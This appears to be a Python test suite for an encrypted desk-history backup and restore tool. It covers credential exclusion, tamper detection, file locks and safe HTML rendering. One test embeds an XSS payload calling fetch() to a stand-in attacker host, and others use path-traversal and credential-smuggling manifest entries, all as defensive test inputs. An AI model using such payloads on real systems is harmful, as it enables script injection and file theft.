"""Real AES-GCM, SQLite/WAL, filesystem locks and inert HTML history recovery."""
import base64
import copy
import gzip
import hashlib
import json
import os
from pathlib import Path
import sqlite3
import struct
import tempfile
import unittest
from unittest import mock

from integrations import cc_desk
from provisioning import desk_history_viewer as viewer
from provisioning import desk_isolation
from provisioning import desk_recovery as recovery
from provisioning.common import SetupError, lock, private_dir, read_private, write_json, write_private


PASSWORD = "a private recovery phrase 247!"


class DeskRecoveryTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(); self.addCleanup(self.temp.cleanup)
        self.root = Path(self.temp.name)
        self.account = private_dir(self.root / "account")
        patch = mock.patch.object(desk_isolation, "_home", return_value=self.account)
        patch.start(); self.addCleanup(patch.stop)
        desk_isolation.ensure_binding("alice", audit_url="https://audit.example.test")
        patch = mock.patch.object(recovery.managed_services, "status", return_value={"status": "not_installed"})
        self.service = patch.start(); self.addCleanup(patch.stop)
        self.state = self.make_instance("original", binding="old-env")
        self.instance = self.state / "instance"
        self.target = self.make_instance("target", binding="new-env")
        self.backup = self.root / "Red-Magic.history"
        self.seed_database(self.instance)
        write_private(self.instance / "claude-config/projects/-example/session.jsonl", '{"type":"user","message":"native text"}\n')
        # None of these files or SQL tables may be implicitly exported.
        for filename in ("home/.claude.json", "secrets/anthropic.key", "secrets/workspace.key",
                         "data/connections/device/identity", "data/web/certificate.key", "outbox/queued.json",
                         "claude-config/.credentials.json", "claude-config/projects/-example/settings.json"):
            write_private(self.instance / filename, "EXCLUDED_" + filename)

    def make_instance(self, name, *, customer="alice", binding="env", origin="https://audit.example.test"):
        state = private_dir(self.root / name)
        instance = private_dir(state / "instance")
        for folder in ("source", "secrets", "data", "home", "claude-config", "outbox"):
            private_dir(instance / folder)
        write_private(instance / "source/server.py", "fixed adapter source\n")
        record = {"schema": 1, "format": cc_desk.FORMAT, "version": "4.16.0", "commit": cc_desk.COMMIT,
                  "customer_id": customer, "binding_id": binding, "port": 17877, "public_host": "",
                  "claude_path": "/trusted/claude", "build_complete": False, "real_model_tested": False,
                  "source_hashes": {"server.py": hashlib.sha256(b"fixed adapter source\n").hexdigest()}}
        write_json(instance / "instance.json", record)
        write_json(instance / "secrets/audit.json", {"schema": 1, "customer_id": customer, "binding_id": binding,
                   "audit_url": origin, "ingest_token": "INGEST_CREDENTIAL_EXCLUDED_" * 2})
        write_private(instance / "secrets/anthropic.key", "API_CREDENTIAL_EXCLUDED_" * 2)
        write_private(instance / "secrets/workspace.key", "WORKSPACE_CREDENTIAL_EXCLUDED_" * 2)
        write_json(instance / "Red-Magic.desk.json", {"schema": 1, "workspace_token": "TARGET_KEPT"})
        return state

    def seed_database(self, instance, *, wal=False, title="测试项目", text="hello <&> world"):
        filename = instance / "data/sessions.sqlite"
        connection = sqlite3.connect(filename)
        os.chmod(filename, 0o600)
        if wal:
            connection.execute("PRAGMA journal_mode=WAL")
            connection.execute("PRAGMA wal_autocheckpoint=0")
        connection.executescript("""
          CREATE TABLE sessions(id TEXT PRIMARY KEY, metadata TEXT NOT NULL, create_request_id TEXT UNIQUE NOT NULL);
          CREATE TABLE events(session_id TEXT NOT NULL, sequence INTEGER NOT NULL, run_id TEXT NOT NULL, data TEXT NOT NULL,
                              PRIMARY KEY(session_id,sequence));
          CREATE TABLE api_requests(id INTEGER PRIMARY KEY, at INTEGER NOT NULL, session_id TEXT, model TEXT NOT NULL,
               input_tokens INTEGER NOT NULL, output_tokens INTEGER NOT NULL, cache_read_tokens INTEGER NOT NULL,
               cache_creation_tokens INTEGER NOT NULL, cost_usd REAL NOT NULL, duration_ms INTEGER NOT NULL,
               ttft_ms INTEGER, source TEXT, request_id TEXT UNIQUE, prompt_id TEXT);
          CREATE TABLE web_sessions(id TEXT PRIMARY KEY, secret_hash TEXT, token_hash TEXT);
          CREATE TABLE web_settings(id INTEGER, totp_secret TEXT, pending_secret TEXT);
          CREATE TABLE native_roots(device_id TEXT, path_key TEXT, root TEXT);
        """)
        metadata = {"id": "session-1", "title": title, "projectPath": "/private/customer/project",
                    "createdAt": "2026-11-22T10:00:00Z", "updatedAt": "2026-11-22T11:00:00Z", "model": "model-test",
                    "device": {"id": "device-1", "name": "customer-device"},
                    "activeRun": {"id": "run-1", "status": "running", "connectionId": "old-connection"},
                    "prompt": {"secret": "EXCLUDED_PROMPT_CONTROL_SECRET"}}
        event = {"sessionId": "session-1", "sequence": 1, "runId": "run-1", "createdAt": "2026-11-22T10:30:00Z",
                 "payload": {"type": "message.user", "messageId": "message-1", "text": text}}
        connection.execute("INSERT INTO sessions VALUES(?,?,?)", ("session-1", json.dumps(metadata), "creation-1"))
        connection.execute("INSERT INTO events VALUES(?,?,?,?)", ("session-1", 1, "run-1", json.dumps(event)))
        connection.execute("INSERT INTO api_requests VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                           (1, 1795341600, "session-1", "model-test", 100, 20, 0, 0, .001, 1000, 100, "otel", "request-1", "prompt-1"))
        connection.execute("INSERT INTO web_sessions VALUES('old-session','EXCLUDED_WEB_SECRET','EXCLUDED_TOKEN_HASH')")
        connection.execute("INSERT INTO web_settings VALUES(1,'EXCLUDED_TOTP_SECRET','EXCLUDED_TOTP_PENDING')")
        connection.execute("INSERT INTO native_roots VALUES('device-1','EXCLUDED_SSH_PATH','unused')")
        connection.commit()
        if wal:
            for suffix in ("-wal", "-shm"):
                if Path(str(filename) + suffix).exists():
                    os.chmod(str(filename) + suffix, 0o600)
            self.addCleanup(connection.close)
            return connection
        connection.close()

    def make_backup(self):
        return recovery.create_backup(self.state, self.backup, PASSWORD)

    def restore(self, target=None, preview=None):
        preview = preview or recovery.inspect_backup(self.backup, PASSWORD)
        return recovery.restore_backup(target or self.target, self.backup, PASSWORD, expected_archive=preview["archive"])

    def contents(self, directory):
        return {str(file.relative_to(directory)): file.read_bytes() for file in directory.rglob("*") if file.is_file()}

    def unpack(self):
        """Test-only authenticated plaintext inspection, no production bypass."""
        with recovery._verified_archive(self.backup, PASSWORD) as (source, header, archive):
            reader = recovery.crypto._reader(source, header)
            with gzip.GzipFile(fileobj=reader, mode="rb") as zipped:
                manifest = recovery._manifest(zipped)
                files = {item["path"]: recovery._exact(zipped, item["size"]) for item in manifest["entries"]}
                self.assertFalse(zipped.read(1))
            return manifest, files

    def seal(self, manifest, files, *, target=None, suffix=b"", header_change=None):
        """Create authenticated adversarial fixtures with real primitives."""
        target = target or self.root / "altered.history"
        Cipher, algorithms, modes, _ = recovery.crypto._crypto()
        salt, nonce = os.urandom(16), os.urandom(12)
        header = {"schema": 1, "format": recovery.FORMAT, "cipher": "AES-256-GCM", "compression": "gzip",
                  "kdf": {"name": "scrypt", "n": recovery.crypto.SCRYPT_N, "r": recovery.crypto.SCRYPT_R,
                          "p": recovery.crypto.SCRYPT_P, "salt": base64.b64encode(salt).decode()},
                  "nonce": base64.b64encode(nonce).decode()}
        if header_change:
            header_change(header)
        raw = recovery._canonical(header)
        aad = recovery.MAGIC + struct.pack(">I", len(raw)) + raw
        inventory = recovery._canonical(manifest)
        plain = (recovery.PLAIN_MAGIC + struct.pack(">I", len(inventory)) + inventory
                 + b"".join(files[entry["path"]] for entry in manifest["entries"]) + suffix)
        cipher = Cipher(algorithms.AES(recovery.crypto._derive(PASSWORD, salt)), modes.GCM(nonce)).encryptor()
        cipher.authenticate_additional_data(aad)
        write_private(target, aad + cipher.update(gzip.compress(plain)) + cipher.finalize() + cipher.tag)
        return target

    def assert_error(self, reason, function, *args, **kwargs):
        with self.assertRaises(recovery.DeskRecoveryError) as caught:
            function(*args, **kwargs)
        self.assertEqual(caught.exception.reason, reason)

    def test_round_trip_creates_inert_readable_archive_and_preserves_live_data(self):
        self.seed_database(self.target / "instance", title="existing target history")
        before = self.contents(self.target / "instance")
        preview = self.make_backup()
        self.assertEqual(preview["counts"], {"sessions": 1, "events": 1, "usage": 1, "native_files": 1})
        result = self.restore(preview=preview)
        self.assertEqual(result["status"], "restored_read_only")
        self.assertEqual(result["target_binding_id"], "new-env")
        self.assertEqual(Path(result["history_dir"]).name, preview["archive"]["sha256"])
        for name, content in before.items():
            self.assertEqual((self.target / "instance" / name).read_bytes(), content, name)
        for field in ("service_started", "requests_replayed", "credentials_restored", "live_data_modified", "native_resume_supported"):
            self.assertIs(result[field], False)
        self.assertIn("只读历史存档", Path(result["index_file"]).read_text())
        restored = self.contents(Path(result["history_dir"]))
        self.assertFalse(any(name.endswith(".sqlite") for name in restored))
        self.assertIn(b"hello", restored["history/events.jsonl"])
        self.assertIs(json.loads(restored["history/sessions.jsonl"])["active_run"], None)
        self.assertTrue(json.loads(restored["history/sessions.jsonl"])["read_only"])

    def test_credentials_and_sqlite_free_pages_are_absent_from_plain_archive(self):
        self.make_backup()
        manifest, files = self.unpack()
        plain = b"".join(files.values()) + recovery._canonical(manifest)
        for marker in (b"EXCLUDED_", b"API_CREDENTIAL", b"INGEST_CREDENTIAL", b"WORKSPACE_CREDENTIAL"):
            self.assertNotIn(marker, plain)
        self.assertNotIn(b"hello", self.backup.read_bytes())
        self.assertNotIn(b"native text", self.backup.read_bytes())
        self.assertEqual(set(files), {*recovery.BASE_FILES, "native/-example/session.jsonl"})

    def test_encryption_uses_unique_salt_nonce_and_no_plain_credentials(self):
        first = self.make_backup()
        second = self.root / "another.history"
        later = recovery.create_backup(self.state, second, PASSWORD)
        self.assertNotEqual(first["archive"]["sha256"], later["archive"]["sha256"])
        self.assertEqual(first["counts"], later["counts"])
        self.assertEqual(self.backup.stat().st_mode & 0o777, 0o600)

    def test_source_sqlite_and_credential_files_are_byte_preserved(self):
        before = self.contents(self.instance)
        self.make_backup()
        after = self.contents(self.instance)
        for name, data in before.items():
            self.assertEqual(after[name], data, name)
        self.assertEqual(set(after) - set(before), {".installer.lock"})

    def test_wal_only_committed_history_is_included_without_checkpointing_original(self):
        filename = self.instance / "data/sessions.sqlite"
        filename.unlink()
        connection = self.seed_database(self.instance, wal=True, text="committed-in-wal")
        before = {name: Path(str(filename) + name).read_bytes() for name in ("", "-wal")}
        self.make_backup()
        _, files = self.unpack()
        self.assertIn(b"committed-in-wal", files["history/events.jsonl"])
        for suffix, data in before.items():
            self.assertEqual(Path(str(filename) + suffix).read_bytes(), data)
        self.assertIsNotNone(connection.execute("SELECT id FROM sessions").fetchone())

    def test_no_database_but_native_history_can_be_backed_up(self):
        (self.instance / "data/sessions.sqlite").unlink()
        result = self.make_backup()
        self.assertEqual(result["counts"], {"sessions": 0, "events": 0, "usage": 0, "native_files": 1})
        restored = self.restore()
        self.assertIn("没有工作区会话记录", Path(restored["index_file"]).read_text())

    def test_empty_instance_has_no_fake_successful_backup(self):
        self.assert_error("nothing_to_backup", recovery.create_backup, self.target, self.backup, PASSWORD)
        self.assertFalse(self.backup.exists())

    def test_legacy_json_is_not_silently_skipped(self):
        write_private(self.target / "instance/data/legacy.json", "{}")
        self.assert_error("invalid_state", recovery.create_backup, self.target, self.backup, PASSWORD)

    def test_usage_table_may_be_absent(self):
        with sqlite3.connect(self.instance / "data/sessions.sqlite") as connection:
            connection.execute("DROP TABLE api_requests")
        self.assertEqual(self.make_backup()["counts"]["usage"], 0)

    def test_sql_view_cannot_replace_approved_table(self):
        with sqlite3.connect(self.instance / "data/sessions.sqlite") as connection:
            connection.executescript("DROP TABLE sessions; CREATE VIEW sessions AS SELECT 'x' AS id, '{}' AS metadata, 'x' AS create_request_id;")
        self.assert_error("invalid_state", self.make_backup)
        self.assertFalse(self.backup.exists())

    def test_invalid_event_reference_is_not_exported(self):
        with sqlite3.connect(self.instance / "data/sessions.sqlite") as connection:
            connection.execute("UPDATE events SET session_id='other-customer'")
        with self.assertRaises(recovery.DeskRecoveryError):
            self.make_backup()
        self.assertFalse(self.backup.exists())

    def test_source_database_failure_keeps_temporary_plaintext_unpublished(self):
        write_private(self.instance / "data/sessions.sqlite", b"not sqlite")
        with self.assertRaises(recovery.DeskRecoveryError):
            self.make_backup()
        self.assertFalse(self.backup.exists())
        self.assertFalse(list(self.state.glob(".desk-history-*")))

    def test_native_complete_json_without_final_newline_preserves_exact_bytes(self):
        raw = b'{"type":"user","message":"complete"}'
        write_private(self.instance / "claude-config/projects/-example/session.jsonl", raw)
        self.make_backup()
        result = self.restore()
        self.assertEqual((Path(result["history_dir"]) / "native/-example/session.jsonl").read_bytes(), raw)

    def test_native_truncated_or_binary_bytes_refuse_backup(self):
        file = self.instance / "claude-config/projects/-example/session.jsonl"
        for raw in (b'{"type":"user","partial":"unfinished', b'{"type":"user","message":"\xff"}\n',
                    (self.instance / "data/sessions.sqlite").read_bytes()):
            with self.subTest(length=len(raw)):
                write_private(file, raw)
                with self.assertRaises(recovery.DeskRecoveryError):
                    self.make_backup()
                self.assertFalse(self.backup.exists())

    def test_native_utf16_or_utf32_is_not_misclassified_as_utf8(self):
        value = '{"type":"user","message":"hello"}'
        for encoding in ("utf-16", "utf-16-le", "utf-16-be", "utf-32", "utf-32-le", "utf-32-be"):
            with self.subTest(encoding=encoding):
                validator = recovery._NativeValidator()
                with self.assertRaises(SetupError):
                    validator.feed(value.encode(encoding))
                    validator.finish()

    def test_authenticated_sqlite_disguised_as_native_jsonl_is_refused(self):
        self.make_backup(); manifest, files = self.unpack()
        entry = manifest["entries"][-1]
        raw = (self.instance / "data/sessions.sqlite").read_bytes()
        files[entry["path"]] = raw
        entry.update(size=len(raw), sha256=hashlib.sha256(raw).hexdigest())
        other = self.seal(manifest, files)
        self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)
        expected = {"size": other.stat().st_size, "sha256": hashlib.sha256(other.read_bytes()).hexdigest(),
                    "identity": list(recovery._signature(other.stat()))}
        with self.assertRaises(recovery.DeskRecoveryError):
            recovery.restore_backup(self.target, other, PASSWORD, expected_archive=expected)
        history = self.target / "instance/history-restores"
        self.assertFalse(history.exists() and list(history.iterdir()))

    def test_authenticated_non_utf8_base_jsonl_is_refused_during_preview(self):
        self.make_backup(); original, original_files = self.unpack()
        for encoding in ("utf-16", "utf-32"):
            with self.subTest(encoding=encoding):
                manifest, files = copy.deepcopy(original), dict(original_files)
                entry = manifest["entries"][0]
                raw = files[entry["path"]].decode("utf-8").strip().encode(encoding) + b"\n"
                files[entry["path"]] = raw
                entry.update(size=len(raw), sha256=hashlib.sha256(raw).hexdigest())
                other = self.seal(manifest, files)
                self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_static_html_escapes_titles_events_and_native_content(self):
        filename = self.instance / "data/sessions.sqlite"
        filename.unlink()
        attack = '</pre><script>fetch("https://attacker.invalid")</script><img src=x onerror=alert(1)>'
        self.seed_database(self.instance, title=attack, text=attack)
        write_private(self.instance / "claude-config/projects/-example/session.jsonl", json.dumps({"type": "user", "message": attack}) + "\n")
        self.make_backup(); result = self.restore()
        for name, raw in self.contents(Path(result["history_dir"])).items():
            if name.endswith(".html"):
                text = raw.decode()
                self.assertNotIn("<script>", text)
                self.assertNotIn("<img", text)
                self.assertIn("Content-Security-Policy", text)
                self.assertIn("script-src &#x27;none&#x27;", text)
                self.assertIn("connect-src &#x27;none&#x27;", text)
        pages = b"".join(file.read_bytes() for file in (Path(result["history_dir"]) / "pages").glob("*.html"))
        self.assertIn(b"&lt;script&gt;", pages)

    def test_viewer_paginates_without_discarding_long_record_text(self):
        write_private(self.instance / "claude-config/projects/-example/session.jsonl", json.dumps({"type": "user", "message": "BEGIN_" + "<>&" * 2000 + "_END"}) + "\n")
        self.make_backup()
        with mock.patch.object(viewer, "PAGE_BYTES", 5000), mock.patch.object(viewer, "TEXT_CHUNK", 200):
            result = self.restore()
        pages = list((Path(result["history_dir"]) / "pages").glob("native-*.html"))
        self.assertGreater(len(pages), 1)
        text = "".join(file.read_text() for file in pages)
        self.assertIn("BEGIN_", text); self.assertIn("_END", text)

    def test_deep_event_does_not_expand_with_pretty_indentation(self):
        payload = [1] * 10000
        for depth in range(200):
            payload = [payload]
        filename = self.instance / "data/sessions.sqlite"
        with sqlite3.connect(filename) as connection:
            row = json.loads(connection.execute("SELECT data FROM events").fetchone()[0])
            row["payload"]["large_nested_output"] = payload
            connection.execute("UPDATE events SET data=?", (json.dumps(row, separators=(",", ":")),))
        preview = self.make_backup(); result = self.restore(preview=preview)
        self.assertLess(result["html_bytes"], preview["total_bytes"] * 8 + 20000)

    def test_all_restored_files_and_directories_are_private(self):
        self.make_backup(); result = self.restore()
        root = Path(result["history_dir"])
        for item in [root, *root.rglob("*")]:
            self.assertEqual(item.stat().st_mode & 0o777, 0o700 if item.is_dir() else 0o600, str(item))

    def test_preflight_missing_is_read_only(self):
        missing = self.root / "missing"
        self.assert_error("not_prepared", recovery.preflight, missing)
        self.assertFalse(missing.exists())

    def test_preflight_existing_does_not_create_locks_or_directories(self):
        before = {str(p.relative_to(self.state)) for p in self.state.rglob("*")}
        self.assertEqual(recovery.preflight(self.state)["status"], "ready")
        self.assertEqual(before, {str(p.relative_to(self.state)) for p in self.state.rglob("*")})

    def test_unbound_os_identity_is_not_implicitly_adopted(self):
        with mock.patch.object(desk_isolation, "check_instance", return_value={"status": "unbound"}), mock.patch.object(desk_isolation, "ensure_binding") as ensure:
            self.assert_error("unbound", recovery.preflight, self.state)
            ensure.assert_not_called()

    def test_source_hash_mismatch_prevents_backup(self):
        write_private(self.instance / "source/server.py", "modified source")
        self.assert_error("invalid_state", self.make_backup)
        self.assertFalse(self.backup.exists())

    def test_pending_runtime_or_source_transaction_blocks_before_crypto(self):
        with mock.patch.object(cc_desk, "_managed_start_guard", side_effect=SetupError("pending")), mock.patch.object(recovery, "_write_encrypted") as encrypt:
            self.assert_error("invalid_state", self.make_backup)
            encrypt.assert_not_called()

    def test_running_service_rejected_without_stopping_it(self):
        self.service.return_value = {"status": "running", "active": True, "process_id": 43}
        self.assert_error("service_running", self.make_backup)
        self.assertFalse((self.state / "services").exists())

    def test_unverified_stopped_service_is_not_assumed_safe(self):
        self.service.return_value = {"status": "stopped", "active": False, "process_id": 0, "runtime_verified": False}
        self.assert_error("service_unknown", self.make_backup)

    def test_verified_stopped_and_disabled_service_are_accepted(self):
        for status in ("stopped", "disabled"):
            with self.subTest(status=status):
                self.service.return_value = {"status": status, "active": False, "process_id": 0, "runtime_verified": True}
                self.assertEqual(recovery.preflight(self.state)["status"], "ready")

    def test_foreground_instance_lock_refuses_backup(self):
        with lock(self.instance):
            self.assert_error("operation_busy", self.make_backup)
        self.assertFalse(self.backup.exists())

    def test_service_control_lock_refuses_restore(self):
        self.make_backup(); preview = recovery.inspect_backup(self.backup, PASSWORD)
        private_dir(self.target / "services")
        with lock(self.target / "services/desk"):
            self.assert_error("operation_busy", self.restore, preview=preview)
        self.assertFalse((self.target / "instance/history-restores").exists())

    def test_service_started_between_preflight_and_lock_is_caught(self):
        self.service.side_effect = [{"status": "not_installed"}, {"status": "running", "active": True, "process_id": 4}]
        self.assert_error("service_running", self.make_backup)
        self.assertFalse(self.backup.exists())

    def test_normalized_origin_matches_default_port_and_uppercase(self):
        connection = json.loads(read_private(self.target / "instance/secrets/audit.json"))
        connection["audit_url"] = "https://AUDIT.EXAMPLE.TEST:443/"
        write_json(self.target / "instance/secrets/audit.json", connection)
        self.make_backup()
        self.assertEqual(self.restore()["status"], "restored_read_only")

    def test_other_customer_archive_is_refused_without_any_restore_directory(self):
        self.make_backup(); manifest, files = self.unpack()
        manifest["customer_id"] = "bob"
        other = self.seal(manifest, files)
        preview = recovery.inspect_backup(other, PASSWORD)
        self.assert_error("scope_mismatch", recovery.restore_backup, self.target, other, PASSWORD, expected_archive=preview["archive"])
        self.assertFalse((self.target / "instance/history-restores").exists())

    def test_other_record_center_archive_is_refused(self):
        self.make_backup(); manifest, files = self.unpack()
        manifest["audit_origin_sha256"] = "0" * 64
        other = self.seal(manifest, files)
        preview = recovery.inspect_backup(other, PASSWORD)
        self.assert_error("scope_mismatch", recovery.restore_backup, self.target, other, PASSWORD, expected_archive=preview["archive"])

    def test_restore_requires_preview(self):
        self.make_backup()
        self.assert_error("preview_required", recovery.restore_backup, self.target, self.backup, PASSWORD)

    def test_changed_file_after_preview_is_refused_before_extraction(self):
        self.make_backup(); preview = recovery.inspect_backup(self.backup, PASSWORD)
        write_private(self.backup, self.backup.read_bytes())
        self.assert_error("archive_changed", self.restore, preview=preview)
        self.assertFalse((self.target / "instance/history-restores").exists())

    def test_mutated_ciphertext_and_wrong_password_fail_authentication_first(self):
        self.make_backup()
        with mock.patch.object(recovery, "_members", side_effect=AssertionError("must authenticate first")):
            self.assert_error("decryption_failed", recovery.inspect_backup, self.backup, "wrong-but-long-password")
            raw = bytearray(self.backup.read_bytes()); raw[-1] ^= 1
            write_private(self.backup, bytes(raw))
            self.assert_error("decryption_failed", recovery.inspect_backup, self.backup, PASSWORD)

    def test_truncated_ciphertext_is_rejected(self):
        self.make_backup(); write_private(self.backup, self.backup.read_bytes()[:-35])
        with self.assertRaises(recovery.DeskRecoveryError):
            recovery.inspect_backup(self.backup, PASSWORD)

    def test_high_cost_kdf_parameter_is_refused_before_derivation(self):
        self.make_backup(); manifest, files = self.unpack()
        other = self.seal(manifest, files, header_change=lambda header: header["kdf"].update(n=2**30))
        with mock.patch.object(recovery.crypto, "_derive", side_effect=AssertionError("attacker KDF must not run")):
            self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_manifest_path_traversal_is_refused(self):
        self.make_backup(); manifest, files = self.unpack()
        old = manifest["entries"][-1]["path"]
        manifest["entries"][-1]["path"] = "native/../../escaped.jsonl"
        files["native/../../escaped.jsonl"] = files.pop(old)
        other = self.seal(manifest, files)
        self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_manifest_cannot_smuggle_credentials_or_database(self):
        self.make_backup(); original, original_files = self.unpack()
        for name in ("secrets/anthropic.key", "data/sessions.sqlite", "native/credentials.json", "/native/absolute.jsonl"):
            with self.subTest(name=name):
                manifest, files = copy.deepcopy(original), dict(original_files)
                old = manifest["entries"][-1]["path"]
                manifest["entries"][-1]["path"] = name
                files[name] = files.pop(old)
                other = self.seal(manifest, files)
                self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_member_digest_and_trailing_data_are_verified(self):
        self.make_backup(); manifest, files = self.unpack()
        manifest["entries"][0]["sha256"] = "0" * 64
        bad_hash = self.seal(manifest, files)
        self.assert_error("invalid_archive", recovery.inspect_backup, bad_hash, PASSWORD)
        manifest, files = self.unpack()
        extra = self.seal(manifest, files, suffix=b"unexpected")
        self.assert_error("invalid_archive", recovery.inspect_backup, extra, PASSWORD)

    def test_manifest_counters_and_event_relationships_are_verified(self):
        self.make_backup(); manifest, files = self.unpack()
        manifest["counts"]["events"] = 2
        other = self.seal(manifest, files)
        self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)
        manifest, files = self.unpack()
        row = json.loads(files["history/events.jsonl"])
        row["session_id"] = "not-present"
        raw = recovery._canonical(row) + b"\n"
        files["history/events.jsonl"] = raw
        manifest["entries"][1].update(size=len(raw), sha256=hashlib.sha256(raw).hexdigest())
        other = self.seal(manifest, files)
        self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_negative_and_boolean_manifest_sizes_rejected(self):
        self.make_backup(); original, files = self.unpack()
        for bad in (-1, True, recovery.MAX_TOTAL + 1):
            with self.subTest(size=bad):
                manifest = copy.deepcopy(original)
                manifest["entries"][0]["size"] = bad
                other = self.seal(manifest, files)
                self.assert_error("invalid_archive", recovery.inspect_backup, other, PASSWORD)

    def test_native_symlink_is_never_followed(self):
        native = self.instance / "claude-config/projects/-example/session.jsonl"
        native.unlink(); native.symlink_to(self.instance / "secrets/anthropic.key")
        self.assert_error("invalid_state", self.make_backup)
        self.assertFalse(self.backup.exists())

    def test_native_directory_symlink_is_never_followed(self):
        target = self.instance / "claude-config/projects/link"
        target.symlink_to(self.root, target_is_directory=True)
        self.assert_error("invalid_state", self.make_backup)

    def test_native_hardlink_is_refused(self):
        source = self.instance / "claude-config/projects/-example/session.jsonl"
        os.link(source, self.root / "alias")
        self.assert_error("invalid_state", self.make_backup)

    def test_archive_hardlink_and_world_readable_mode_are_refused(self):
        self.make_backup(); link = self.root / "alias.history"
        os.link(self.backup, link)
        self.assert_error("invalid_state", recovery.inspect_backup, self.backup, PASSWORD)
        link.unlink(); os.chmod(self.backup, 0o644)
        self.assert_error("invalid_state", recovery.inspect_backup, self.backup, PASSWORD)

    def test_world_readable_source_native_file_is_refused(self):
        os.chmod(self.instance / "claude-config/projects/-example/session.jsonl", 0o644)
        self.assert_error("invalid_state", self.make_backup)

    def test_backup_and_restore_never_overwrite_existing_target(self):
        self.make_backup(); original = self.backup.read_bytes()
        self.assert_error("output_exists", self.make_backup)
        self.assertEqual(self.backup.read_bytes(), original)
        result = self.restore(); before = self.contents(Path(result["history_dir"]))
        self.assert_error("output_exists", self.restore)
        self.assertEqual(self.contents(Path(result["history_dir"])), before)

    def test_restore_parent_symlink_is_refused(self):
        self.make_backup()
        outside = private_dir(self.root / "outside")
        (self.target / "instance/history-restores").symlink_to(outside, target_is_directory=True)
        with self.assertRaises(recovery.DeskRecoveryError):
            self.restore()
        self.assertEqual(list(outside.iterdir()), [])

    def test_atomic_publish_refuses_a_racing_existing_empty_directory(self):
        parent = private_dir(self.root / "rename")
        source = private_dir(parent / "candidate")
        destination = private_dir(parent / "already-there")
        write_private(source / "proof", "private")
        with recovery._dirfd(parent) as fd:
            self.assert_error("output_exists", recovery._publish_directory, fd, source.name, destination.name)
        self.assertTrue((source / "proof").is_file())
        self.assertEqual(list(destination.iterdir()), [])

    def test_copy_destination_open_failure_does_not_leak_source_descriptor(self):
        source = self.instance / "data/sessions.sqlite"
        destination = self.root / "blocked-copy"
        original = os.open
        def failing(file, flags, *args, **kwargs):
            if file == destination:
                raise OSError("destination full")
            return original(file, flags, *args, **kwargs)
        before = len(os.listdir("/proc/self/fd"))
        with mock.patch.object(recovery.os, "open", side_effect=failing):
            with self.assertRaises(OSError):
                recovery._copy_checked(source, destination, recovery.MAX_DATABASE)
        self.assertEqual(len(os.listdir("/proc/self/fd")), before)

    def test_viewer_failure_keeps_live_state_and_publishes_nothing(self):
        self.make_backup(); before = self.contents(self.target / "instance")
        with mock.patch.object(viewer, "create_viewer", side_effect=SetupError("viewer failed")):
            self.assert_error("backup_failed", self.restore)
        for name, data in before.items():
            self.assertEqual((self.target / "instance" / name).read_bytes(), data)
        self.assertEqual(list((self.target / "instance/history-restores").iterdir()), [])

    def test_restore_fsync_after_publish_reports_preserved_uncertain_result(self):
        self.make_backup(); preview = recovery.inspect_backup(self.backup, PASSWORD)
        original = os.fsync
        expected_root = str(self.target / "instance/history-restores")
        def failing(fd):
            if os.readlink("/proc/self/fd/" + str(fd)) == expected_root:
                raise OSError("disk persistence uncertain")
            return original(fd)
        with mock.patch.object(recovery.os, "fsync", side_effect=failing):
            with self.assertRaises(recovery.DeskRecoveryError) as caught:
                self.restore(preview=preview)
        self.assertEqual(caught.exception.reason, "publication_uncertain")
        destination = Path(caught.exception.published_path)
        self.assertEqual(destination.name, preview["archive"]["sha256"])
        self.assertTrue((destination / "recovery.json").is_file())
        self.assertTrue((destination / "index.html").is_file())
        self.assertIn(str(destination), str(caught.exception))
        self.assert_error("output_exists", self.restore, preview=preview)

    def test_backup_fsync_after_publish_reports_preserved_uncertain_result(self):
        original = os.fsync
        def failing(fd):
            if self.backup.exists() and os.readlink("/proc/self/fd/" + str(fd)) == str(self.root):
                raise OSError("disk persistence uncertain")
            return original(fd)
        with mock.patch.object(recovery.os, "fsync", side_effect=failing):
            with self.assertRaises(recovery.DeskRecoveryError) as caught:
                self.make_backup()
        self.assertEqual(caught.exception.reason, "publication_uncertain")
        self.assertEqual(caught.exception.published_path, str(self.backup))
        self.assertTrue(self.backup.is_file())
        self.assertEqual(self.backup.stat().st_nlink, 1)
        self.assertEqual(recovery.inspect_backup(self.backup, PASSWORD)["counts"]["sessions"], 1)

    def test_backup_link_error_after_effect_is_classified_uncertain(self):
        original = os.link
        def failing(*args, **kwargs):
            original(*args, **kwargs)
            raise OSError("reply lost after filesystem effect")
        with mock.patch.object(recovery.os, "link", side_effect=failing):
            with self.assertRaises(recovery.DeskRecoveryError) as caught:
                self.make_backup()
        self.assertEqual(caught.exception.reason, "publication_uncertain")
        self.assertTrue(self.backup.is_file())
        self.assertEqual(self.backup.stat().st_nlink, 1)
        self.assertEqual(recovery.inspect_backup(self.backup, PASSWORD)["counts"]["sessions"], 1)

    def test_restore_rename_error_after_effect_is_classified_uncertain(self):
        self.make_backup()
        original = recovery._publish_directory
        def failing(*args, **kwargs):
            original(*args, **kwargs)
            raise OSError("reply lost after filesystem effect")
        with mock.patch.object(recovery, "_publish_directory", side_effect=failing):
            with self.assertRaises(recovery.DeskRecoveryError) as caught:
                self.restore()
        self.assertEqual(caught.exception.reason, "publication_uncertain")
        self.assertTrue((Path(caught.exception.published_path) / "index.html").is_file())

    def test_not_enough_disk_refuses_before_backup_or_restore_publication(self):
        with mock.patch.object(recovery.shutil, "disk_usage", return_value=mock.Mock(free=1)):
            self.assert_error("insufficient_space", self.make_backup)
        self.make_backup()
        with mock.patch.object(recovery.shutil, "disk_usage", return_value=mock.Mock(free=1)):
            self.assert_error("insufficient_space", self.restore)
        self.assertFalse((self.target / "instance/history-restores").exists())

    def test_export_and_native_limits_fail_without_partial_final_archive(self):
        with mock.patch.object(recovery, "MAX_SESSIONS", 0):
            self.assert_error("capacity_exceeded", self.make_backup)
        with mock.patch.object(recovery, "MAX_NATIVE_FILES", 0):
            self.assert_error("capacity_exceeded", self.make_backup)
        with mock.patch.object(recovery, "MAX_TOTAL", 10):
            self.assert_error("capacity_exceeded", self.make_backup)
